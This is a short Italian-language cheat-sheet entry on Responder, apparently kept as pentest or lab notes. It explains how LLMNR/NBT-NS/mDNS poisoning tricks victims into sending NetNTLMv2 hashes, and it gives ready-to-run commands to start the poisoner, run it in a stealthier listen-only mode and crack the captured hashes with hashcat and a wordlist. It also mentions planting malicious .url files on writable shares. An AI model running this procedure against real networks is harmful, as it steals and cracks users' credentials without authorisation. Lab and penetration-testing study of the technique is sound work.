# Responder — Poisoning LLMNR/NBT-NS/mDNS e cattura hash

Ascolta sulla rete e risponde alle query LLMNR/NBT-NS/mDNS (e SMB/HTTP) fingendosi la risorsa richiesta: le vittime inviano hash **NetNTLMv2** che vengono catturati e craccati offline (hashcat `-m 5600`). Usato anche con file `.url` malevoli su share scrivibili.

## Uso

```bash
# Listener completo sull'interfaccia VPN/lab
sudo responder -I tun0

# Solo cattura, senza poisoning (più stealth)
sudo responder -I tun0 -A

# Crack degli hash catturati (in /usr/share/responder/logs/)
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

> Fonte: https://github.com/lgandx/Responder
